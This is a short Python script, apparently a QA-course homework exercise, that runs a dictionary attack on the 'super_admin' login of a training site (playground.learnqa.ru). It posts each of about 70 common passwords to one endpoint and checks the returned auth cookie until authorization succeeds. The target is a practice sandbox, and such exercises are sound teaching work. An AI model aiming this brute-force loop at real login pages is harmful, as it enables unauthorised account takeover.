import requests

LOGIN = "super_admin"
URL_PASSWORD = "https://playground.learnqa.ru/ajax/api/get_secret_password_homework"
URL_CHECK = "https://playground.learnqa.ru/ajax/api/check_auth_cookie"

# Top 25 most common passwords by year according to SplashData (Wikipedia)
passwords = [
    "password", "123456", "12345678", "qwerty", "abc123", "monkey", "1234567",
    "letmein", "trustno1", "dragon", "baseball", "111111", "iloveyou", "master",
    "sunshine", "ashley", "bailey", "passw0rd", "shadow", "123123", "654321",
    "superman", "qazwsx", "michael", "Football", "password1", "welcome",
    "jesus", "ninja", "mustang", "123456789", "adobe123", "admin", "1234567890",
    "photoshop", "1234", "12345", "princess", "azerty", "000000", "access",
    "696969", "batman", "football", "1qaz2wsx", "login", "qwertyuiop", "solo",
    "starwars", "121212", "flower", "hottie", "loveme", "zaq1zaq1", "hello",
    "freedom", "whatever", "666666", "!@#$%^&*", "charlie", "aa123456",
    "donald", "qwerty123", "1q2w3e4r", "555555", "lovely", "7777777",
    "888888", "123qwe",
]

for password in passwords:
    response = requests.post(URL_PASSWORD, data={"login": LOGIN, "password": password})
    auth_cookie = response.cookies.get("auth_cookie")
    check_response = requests.post(URL_CHECK, cookies={"auth_cookie": auth_cookie})
    print("password:", password, "->", check_response.text)

    if check_response.text == "You are authorized":
        print("Верный пароль:", password)
        print("Ответ:", check_response.text)
        break
